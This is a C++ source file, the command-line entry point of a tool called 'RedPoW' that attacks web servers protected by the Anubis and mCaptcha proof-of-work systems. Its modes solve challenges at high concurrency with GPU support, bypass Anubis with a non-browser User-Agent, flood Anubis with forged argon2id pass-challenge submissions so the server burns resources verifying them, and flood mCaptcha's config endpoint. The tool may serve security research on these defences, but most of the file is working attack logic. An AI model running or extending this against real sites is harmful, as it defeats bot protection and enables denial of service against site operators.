#include <vendor/argparse/argparse.hpp>

#include <iostream>
#include <string>
#include <format>
#include <thread>
#include <algorithm>
#include <functional>
#include <exception>
#include <atomic>
#include <memory>
#include <chrono>

#include <batch.h>
#include <solver_mcaptcha.h>
#include <solver_anubis.h>

namespace {

// Options shared by every attack subcommand.
void addCommonArguments(argparse::ArgumentParser& cmd) {
    cmd.add_argument("-a", "--accelerated")
        .help("Use the GPU to solve the proof-of-work")
        .flag();
    cmd.add_argument("-n", "--count")
        .help("Number of times to access the protected resource (1 = single detailed run)")
        .scan<'i', int>()
        .default_value(1);
    cmd.add_argument("-j", "--jobs")
        .help("Max simultaneous network requests (one driver thread issues them together via "
              "the libcurl multi interface). 0 = auto. Sweep this to find where the network, "
              "rather than the solver, becomes the bottleneck.")
        .scan<'i', int>()
        .default_value(0);
    cmd.add_argument("--cpu-threads")
        .help("Number of CPU solver threads (ignored with --accelerated; the GPU uses one "
              "dedicated consumer thread). Default = hardware threads.")
        .scan<'i', int>()
        .default_value(0);
    cmd.add_argument("--window")
        .help("Max accesses kept in flight at once (bounds memory/sockets for large --count). "
              "0 = auto.")
        .scan<'i', int>()
        .default_value(0);
    cmd.add_argument("--max-pending")
        .help("Back-pressure: cap on challenges prefetched ahead of the solver (0 = unlimited). "
              "Server challenges expire, so when the solver is the bottleneck a small value (e.g. "
              "2-4) stops prefetched challenges aging out; leave 0 when network-bound.")
        .scan<'i', int>()
        .default_value(0);
}

// Build engine options from the parsed subcommand.
batch::Options makeOptions(argparse::ArgumentParser& cmd, const std::string& label) {
    batch::Options opts;
    opts.label = label;
    opts.count = static_cast<unsigned long>(cmd.get<int>("--count"));
    opts.gpu = cmd.get<bool>("--accelerated");
    opts.verbose = true;

    int jobs = cmd.get<int>("--jobs");
    opts.concurrency = jobs > 0 ? static_cast<unsigned>(jobs)
                                : static_cast<unsigned>(std::min<unsigned long>(opts.count, 64));

    int cpu = cmd.get<int>("--cpu-threads");
    if (cpu > 0) {
        opts.cpu_threads = static_cast<unsigned>(cpu);
    } else {
        unsigned hw = std::thread::hardware_concurrency();
        opts.cpu_threads = hw ? hw : 4;
    }

    int window = cmd.get<int>("--window");
    opts.window = window > 0 ? static_cast<unsigned long>(window) : 0;

    int max_pending = cmd.get<int>("--max-pending");
    opts.max_pending_solves = max_pending > 0 ? static_cast<unsigned long>(max_pending) : 0;
    return opts;
}

int runSubcommand(argparse::ArgumentParser& cmd, const std::string& label,
                  const std::function<std::unique_ptr<batch::Job>()>& factory,
                  const std::function<void(bool /*gpu*/)>& singleRun) {
    int count = cmd.get<int>("--count");
    if (count < 1) {
        std::cerr << "--count must be at least 1" << std::endl;
        return 1;
    }
    bool gpu = cmd.get<bool>("--accelerated");

    if (count == 1) {
        try {
            singleRun(gpu);
        } catch (const std::exception& err) {
            std::cerr << "Error: " << err.what() << std::endl;
            return 1;
        }
        return 0;
    }

    batch::Options opts = makeOptions(cmd, label);
    std::cout << std::format("Running {} {} access(es): up to {} concurrent request(s), {} solver{}.",
                             opts.count, label, opts.concurrency,
                             opts.gpu ? 1 : opts.cpu_threads, opts.gpu ? " (GPU)" : " CPU thread(s)")
              << std::endl;
    batch::Metrics metrics = batch::run(opts, factory);
    metrics.print(std::cout);
    return metrics.failed == 0 ? 0 : 1;
}

// mCaptcha "config flood": fetch the form page once, then POST to the PoW config endpoint
// `--count` times as fast as possible (no challenge solving, no verification).
int runConfigFlood(argparse::ArgumentParser& cmd, const std::string& url) {
    int count = cmd.get<int>("--count");
    if (count < 1) {
        std::cerr << "--count must be at least 1" << std::endl;
        return 1;
    }

    mcaptcha::ConfigTarget target;
    unsigned long long page_bytes = 0; // the one-time page fetch is a protected-resource request
    try {
        mcaptcha::mCaptchaSolver solver(url);
        target = solver.fetchConfigTarget();
        page_bytes = batch::requestBytesSent(*solver.session);
    } catch (const std::exception& err) {
        std::cerr << "Error fetching page: " << err.what() << std::endl;
        return 1;
    }

    batch::Options opts = makeOptions(cmd, "mcaptcha-config");
    opts.gpu = false;              // nothing is solved in flood mode
    opts.cpu_threads = 1;          // no solver stage runs; don't spawn idle solver threads
    opts.max_pending_solves = 0;   // no solve stage to back-pressure
    std::cout << std::format("Config flood: POSTing {} request(s) to {} at up to {} concurrent.",
                             opts.count, target.url, opts.concurrency)
              << std::endl;
    batch::Metrics metrics = batch::run(opts, [target] { return mcaptcha::makeConfigFloodJob(target); });
    metrics.bytes_protected += page_bytes; // count the initial page GET
    metrics.print(std::cout);
    return metrics.failed == 0 ? 0 : 1;
}

// Anubis user-agent bypass: request the protected URL `--count` times with a non-browser (empty or
// user-supplied) User-Agent, which Anubis may let straight through without a challenge. Each
// response is inspected rather than assumed, and the number let through is reported.
int runUaBypass(argparse::ArgumentParser& cmd, const std::string& url) {
    int count = cmd.get<int>("--count");
    if (count < 1) {
        std::cerr << "--count must be at least 1" << std::endl;
        return 1;
    }
    // UA precedence: an explicit --user-agent wins; else --ua-default uses the solver's browser UA;
    // else empty (no User-Agent header).
    std::string ua = cmd.get<std::string>("--user-agent");
    if (!cmd.is_used("--user-agent") && cmd.get<bool>("--ua-default")) {
        ua = anubis::kBrowserUserAgent;
    }

    auto challenged = std::make_shared<std::atomic<uint64_t>>(0);

    batch::Options opts = makeOptions(cmd, "anubis-bypass");
    opts.gpu = false;
    opts.cpu_threads = 1;         // no solver stage runs
    opts.max_pending_solves = 0;
    opts.verbose = false;         // we print our own classified summary instead of per-request lines

    std::cout << std::format("UA bypass: {} request(s) to {} with User-Agent \"{}\" at up to {} concurrent.",
                             count, url, ua, opts.concurrency)
              << std::endl;

    batch::Metrics metrics = batch::run(opts, [url, ua, challenged] {
        return anubis::makeUaBypassJob(url, ua, challenged);
    });

    const uint64_t ch = challenged->load();
    const uint64_t through = metrics.succeeded;
    const uint64_t errors = metrics.failed >= ch ? metrics.failed - ch : 0;
    const double rate = metrics.wall_seconds > 0 ? static_cast<double>(metrics.attempted) / metrics.wall_seconds : 0.0;

    std::cout << "\n==================== results ====================\n";
    std::cout << std::format("requests      : {} in {:.3f} s ({:.1f} req/s)\n",
                             metrics.attempted, metrics.wall_seconds, rate);
    std::cout << std::format("let through   : {} / {}  (no challenge served)\n", through, metrics.attempted);
    std::cout << std::format("challenged    : {}  (Anubis served a challenge)\n", ch);
    std::cout << std::format("errors        : {}  (transport failure or HTTP >= 400)\n", errors);
    std::cout << std::format("bytes sent    : {} total (challenge {}, protected resource {})\n",
                             batch::humanBytes(metrics.bytes_challenge + metrics.bytes_protected),
                             batch::humanBytes(metrics.bytes_challenge),
                             batch::humanBytes(metrics.bytes_protected));
    std::cout << "=================================================\n";

    return errors == static_cast<uint64_t>(count) ? 1 : 0;
}

// Anubis argon2id flood: obtain an argon2id challenge, then fire `--count` forged pass-challenge
// submissions with distinct untested nonces as fast as possible (never running argon2id). The
// attack is only meaningful against argon2id (memory-hard to verify), so other challenge types are
// fatal; a let-through (redirect, no challenge) is warned once but tolerated while we keep probing.
int runArgonFlood(argparse::ArgumentParser& cmd, const std::string& url) {
    int count = cmd.get<int>("--count");
    if (count < 1) {
        std::cerr << "--count must be at least 1" << std::endl;
        return 1;
    }

    auto solver = std::make_shared<anubis::AnubisSolver>(url);

    unsigned long long probe_bytes = 0; // every probe GET is challenge traffic (fetching the challenge)
    bool warned_let_through = false;
    for (;;) {
        anubis::Algorithm alg;
        try {
            alg = solver->probeChallenge();
        } catch (const std::exception& err) {
            std::cerr << "Error probing for a challenge: " << err.what() << std::endl;
            return 1;
        }
        probe_bytes += batch::requestBytesSent(*solver->session);
        if (alg == anubis::Algorithm::argon2id) {
            break; // got what we want — proceed to the flood
        }
        if (alg == anubis::Algorithm::unset) {
            if (!warned_let_through) {
                std::cerr << "Warning: the server let the request through with no challenge "
                             "(redirected to the page). Not an argon2id challenge; continuing to "
                             "probe (will not stop unless a non-argon2id challenge is issued)."
                          << std::endl;
                warned_let_through = true;
            }
            std::this_thread::sleep_for(std::chrono::milliseconds(250));
            continue;
        }
        std::cerr << std::format("Warning: the server is presenting a non-argon2id challenge ({}). "
                                 "This attack only targets argon2id; terminating.",
                                 anubis::algorithmName(alg))
                  << std::endl;
        return 1;
    }

    cpr::Cookies cookies = solver->challengeCookies();
    auto nonce_counter = std::make_shared<std::atomic<uint64_t>>(0);

    batch::Options opts = makeOptions(cmd, "anubis-argon2id-flood");
    opts.gpu = false;
    opts.cpu_threads = 1;
    opts.max_pending_solves = 0;
    opts.verbose = false;

    std::cout << std::format("argon2id challenge obtained. Flooding {} forged pass-challenge "
                             "submission(s) with untested nonces at up to {} concurrent.",
                             count, opts.concurrency)
              << std::endl;

    batch::Metrics metrics = batch::run(opts, [solver, nonce_counter, cookies] {
        uint64_t n = nonce_counter->fetch_add(1, std::memory_order_relaxed);
        return anubis::makeArgonFloodJob(solver->buildFakePassURL(n), cookies);
    });

    metrics.bytes_challenge += probe_bytes; // the challenge probe(s) are challenge traffic too

    const uint64_t sent = metrics.succeeded;
    const uint64_t errors = metrics.failed;
    const double rate = metrics.wall_seconds > 0 ? static_cast<double>(metrics.attempted) / metrics.wall_seconds : 0.0;

    std::cout << "\n==================== results ====================\n";
    std::cout << std::format("fake solutions sent : {} in {:.3f} s ({:.1f} /s)\n", sent, metrics.wall_seconds, rate);
    std::cout << std::format("delivery errors     : {}  (transport failure)\n", errors);
    std::cout << std::format("bytes sent          : {} total (challenge {}, protected resource {})\n",
                             batch::humanBytes(metrics.bytes_challenge + metrics.bytes_protected),
                             batch::humanBytes(metrics.bytes_challenge),
                             batch::humanBytes(metrics.bytes_protected));
    std::cout << "=================================================\n";

    return errors == static_cast<uint64_t>(count) ? 1 : 0;
}

} // namespace

int main(int argc, char** argv){
    argparse::ArgumentParser program("RedPoW", "0.0.1");

    argparse::ArgumentParser anubis_command("anubis");
    anubis_command.add_description("Attack an anubis-protected web server");
    anubis_command.add_argument("url")
        .help("The URL of the webserver to attack");
    addCommonArguments(anubis_command);
    anubis_command.add_argument("--ua-bypass")
        .help("Instead of solving: request the URL --count times with a non-browser User-Agent "
              "(see --user-agent), which Anubis may let through without a challenge. Each response "
              "is checked, and the number let straight through is reported.")
        .flag();
    anubis_command.add_argument("--user-agent")
        .help("User-Agent to send in --ua-bypass mode. Default is empty (no User-Agent header).")
        .default_value(std::string(""));
    anubis_command.add_argument("--ua-default")
        .help("In --ua-bypass mode, send the solver's normal browser User-Agent instead of an empty "
              "one (no need to paste it). An explicit --user-agent takes precedence.")
        .flag();
    anubis_command.add_argument("--argon-flood")
        .help("Instead of solving: obtain an argon2id challenge, then POST --count forged "
              "pass-challenge submissions with untested nonces as fast as possible (never runs "
              "argon2id). Terminates if the server issues a non-argon2id challenge.")
        .flag();

    argparse::ArgumentParser mCaptcha_command("mcaptcha");
    mCaptcha_command.add_description("Attack an  mCaptcha-protected HTML form");
    mCaptcha_command.add_argument("url")
        .help("The URL of the website the form is located on");
    addCommonArguments(mCaptcha_command);
    mCaptcha_command.add_argument("--config-flood")
        .help("Instead of solving: fetch the page once, then POST to the PoW config endpoint "
              "--count times as fast as possible (no solving, no verification). Use -j for "
              "concurrency.")
        .flag();

    program.add_subparser(anubis_command);
    program.add_subparser(mCaptcha_command);

    try {
        program.parse_args(argc, argv);
    } catch (const std::exception& err) {
        std::cerr << err.what() << std::endl;
        std::cerr << program;
        return 1;
    }

    if (program.is_subcommand_used("anubis")) {
        std::string url = anubis_command.get<std::string>("url");
        if (anubis_command.get<bool>("--ua-bypass")) {
            return runUaBypass(anubis_command, url);
        }
        if (anubis_command.get<bool>("--argon-flood")) {
            return runArgonFlood(anubis_command, url);
        }
        return runSubcommand(
            anubis_command, "anubis",
            [url] { return anubis::makeJob(url); },
            [&url](bool gpu) {
                anubis::AnubisSolver solver(url);
                cpr::Cookies cookies = solver.accessProtectedResource(gpu);
                std::cout << "Challenge passed. Cookies:" << std::endl;
                for (const auto& c : cookies)
                    std::cout << "  " << c.GetName() << "=" << c.GetValue() << std::endl;
            });
    } else if (program.is_subcommand_used("mcaptcha")) {
        std::string url = mCaptcha_command.get<std::string>("url");
        if (mCaptcha_command.get<bool>("--config-flood")) {
            return runConfigFlood(mCaptcha_command, url);
        }
        return runSubcommand(
            mCaptcha_command, "mcaptcha",
            [url] { return mcaptcha::makeJob(url); },
            [&url](bool gpu) {
                mcaptcha::mCaptchaSolver solver(url);
                cpr::Response res = solver.submitProtectedForm(gpu);
                std::cout << "Form submitted to " << res.url.str() << " (HTTP " << res.status_code << ")" << std::endl;
            });
    } else {
        std::cerr << "You must specify the type of service to attack" << std::endl;
    }

    return 0;
}
